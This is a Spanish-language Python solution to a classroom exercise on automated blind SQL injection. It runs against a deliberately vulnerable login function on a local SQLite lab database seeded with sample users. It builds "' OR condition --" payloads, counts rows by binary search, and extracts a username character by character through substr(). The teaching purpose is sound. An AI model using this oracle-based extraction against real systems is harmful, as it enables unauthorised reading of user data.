#!/usr/bin/env python3
"""Solución Tarea 3 — Ataque blind automatizado (didáctico, SQLite local).

Demuestra cómo un atacante reconstruye información con SOLO respuestas
sí/no del login vulnerable. Objetivo: entender que "no ver datos" no es
protección. Uso: python3 -I solucion_03.py"""
import os
import sqlite3
import sys

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "..", "..", "..", "06_seguridad_sql_injection",
                                "ejemplos"))
from laboratorio_inyeccion import login_vulnerable  # noqa: E402


def pregunta(conn: sqlite3.Connection, condicion_sql: str) -> bool:
    """Convierte una condición SQL en respuesta sí/no usando el login
    vulnerable como oráculo: si devuelve fila, la condición era verdadera."""
    payload = f"' OR {condicion_sql} --"
    return login_vulnerable(conn, payload, "x") is not None


def contar_usuarios(conn: sqlite3.Connection) -> int:
    """Adivina COUNT(*) con búsqueda binaria: log2(n) consultas."""
    consultas = 0
    # primero un límite superior por duplicación
    limite = 1
    while pregunta(conn, f"(SELECT COUNT(*) FROM usuarios) >= {limite}"):
        consultas += 1
        limite *= 2
    consultas += 1
    bajo, alto = limite // 2, limite
    while bajo < alto:                      # búsqueda binaria: ~log2 consultas
        medio = (bajo + alto) // 2
        consultas += 1
        if pregunta(conn, f"(SELECT COUNT(*) FROM usuarios) > {medio}"):
            bajo = medio + 1
        else:
            alto = medio
    print(f"  [contar usuarios: {consultas} consultas]")
    return bajo


def primer_caracter_usuario(conn: sqlite3.Connection, posicion: int) -> str | None:
    """Adivina un carácter con substr() y diccionario de 64 símbolos.
    Peor caso: 64 consultas por carácter."""
    alfabeto = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-"
    for car in alfabeto:
        cond = (f"(SELECT substr((SELECT usuario FROM usuarios "
                f"ORDER BY id LIMIT 1), {posicion}, 1)) = '{car}'")
        if pregunta(conn, cond):
            return car
    return None


def adivinar_primer_usuario(conn: sqlite3.Connection) -> str:
    nombre = ""
    posicion = 1
    consultas = 0
    while posicion <= 20:
        car = primer_caracter_usuario(conn, posicion)
        consultas += 64  # peor caso por posición
        if car is None:
            break
        nombre += car
        posicion += 1
    print(f"  [adivinar nombre: ~{consultas} consultas]")
    return nombre


def main() -> int:
    conn = sqlite3.connect(os.path.join(
        os.path.dirname(os.path.abspath(__file__)), "sol03_lab.db"))
    conn.execute("CREATE TABLE IF NOT EXISTS usuarios (id INTEGER PRIMARY KEY, "
                 "usuario TEXT, clave TEXT)")
    conn.execute("DELETE FROM usuarios")
    for i, (u, c) in enumerate([("ana", "p1"), ("luis", "p2"), ("admin", "p3")], 1):
        conn.execute("INSERT INTO usuarios VALUES (?, ?, ?)", (i, u, c))
    conn.commit()

    print("=== Ataque blind automatizado (solo respuestas sí/no) ===")
    n = contar_usuarios(conn)
    print(f"  Número de usuarios: {n} (real: 3)")
    primer = adivinar_primer_usuario(conn)
    print(f"  Primer usuario: {primer!r} (real: 'ana')")
    # Comprobación: ¿existe 'admin'?
    print("  ¿Existe 'admin'?",
          pregunta(conn, "(SELECT COUNT(*) FROM usuarios WHERE usuario='admin') = 1"))
    conn.close()
    ok = n == 3 and primer == "ana"
    print("\nResultado:", "ADIVINADO COMPLETO (la lección: respuestas sí/no bastan)"
          if ok else "no se adivinó todo; revisa el oráculo")
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
